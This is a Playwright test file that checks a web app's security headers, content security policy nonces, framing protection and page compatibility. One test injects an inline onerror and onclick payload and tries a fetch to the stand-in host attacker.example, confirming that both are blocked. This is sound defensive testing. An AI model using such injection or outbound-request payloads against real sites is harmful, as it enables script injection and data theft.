// The browser security headers, on the production build: present, enforced, and
// not in the app's way on any page.
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { connectDemoCar, expect, test, useStandIns } from "./fixtures";

const PAGES = [
  "/signin", "/signup", "/join", "/auth/callback", "/auth/link", "/home", "/jobs", "/jobs/new", "/jobs/j1",
  "/jobs/j1/live", "/jobs/j1/can", "/jobs/j1/modules", "/jobs/j1/service", "/jobs/j1/copilot", "/jobs/j1/closeout",
  "/report/j1", "/devices", "/knowledge", "/key-programming", "/workshop", "/workshop/billing",
  "/admin/accreditations", "/admin/procedures", "/privacy/accreditation", "/no-such-page",
];

test("pages carry the headers, with a new nonce each time", async ({ request }) => {
  const [a, b] = [await request.get("/signin"), await request.get("/signin")];
  for (const res of [a, b]) {
    const h = res.headers();
    expect(h["x-frame-options"]).toBe("DENY");
    expect(h["x-content-type-options"]).toBe("nosniff");
    expect(h["referrer-policy"]).toBe("strict-origin-when-cross-origin");
    expect(h["permissions-policy"]).toContain("camera=()");
    expect(h["content-security-policy"]).toContain("frame-ancestors 'none'");
    expect(h["cache-control"]).toContain("no-store");
    expect(h["x-powered-by"]).toBeUndefined();
  }
  expect(a.headers()["content-security-policy"]).not.toBe(b.headers()["content-security-policy"]);
});

for (const path of PAGES) {
  test(`${path}: the policy blocks nothing the page needs`, async ({ page, context }) => {
    await useStandIns(context, { signedIn: !/^\/(signin|signup|join|auth)/.test(path) });
    await context.addInitScript(() => {
      const w = window as unknown as { blocked: string[] };
      w.blocked = [];
      document.addEventListener("securitypolicyviolation", (e) => {
        w.blocked.push(`${e.violatedDirective} ${e.blockedURI} ${e.sourceFile}:${e.lineNumber}`);
      });
    });
    await page.goto(path);
    await page.waitForLoadState("networkidle");
    expect(await page.evaluate(() => (window as unknown as { blocked: string[] }).blocked)).toEqual([]);
  });
}

test("injected script does not run and cannot send data elsewhere", async ({ page, context }) => {
  await useStandIns(context, { signedIn: false });
  await page.goto("/signin");
  const result = await page.evaluate(async () => {
    const w = window as unknown as { injected?: boolean };
    const img = document.createElement("div");
    img.innerHTML = `<img src="x:" onerror="window.injected = true">`;
    document.body.append(img);
    const button = document.createElement("div");
    document.body.append(button);
    button.setAttribute("onclick", "window.injected = true");
    button.click();
    await new Promise((r) => setTimeout(r, 200));
    const sent = await fetch("https://attacker.example/", { mode: "no-cors" }).then(() => true, () => false);
    return { injected: w.injected ?? false, sent };
  });
  expect(result).toEqual({ injected: false, sent: false });
});

test("another site cannot frame the app", async ({ page, baseURL }) => {
  // A real server on another port (another origin): a stubbed page would be
  // stopped by Chromium's local network checks before our headers count.
  const site = createServer((_, res) => {
    res.setHeader("Content-Type", "text/html");
    res.end(`<iframe src="${baseURL}/signin"></iframe>`);
  });
  await new Promise<void>((done) => site.listen(0, "127.0.0.1", done));
  try {
    const refused = page.waitForEvent("requestfailed", (r) => r.url() === `${baseURL}/signin`);
    await page.goto(`http://127.0.0.1:${(site.address() as AddressInfo).port}/`);
    expect((await refused).failure()?.errorText).toBe("net::ERR_BLOCKED_BY_RESPONSE");
  } finally {
    site.close();
  }
});

test("a stored file still opens in a new tab", async ({ page, context }) => {
  await useStandIns(context, { signedIn: false });
  await page.goto("/signin");
  const [tab] = await Promise.all([
    page.waitForEvent("popup"),
    // As SchematicsCard does: open the tab first, then point it at the blob.
    page.evaluate(() => {
      const w = window.open("", "_blank")!;
      w.location.href = URL.createObjectURL(new Blob(["evidence"], { type: "text/plain" }));
    }),
  ]);
  await expect(tab.locator("body")).toContainText("evidence");
});

test("the demo car still connects", async ({ page, context }) => {
  await useStandIns(context);
  await connectDemoCar(page);
});
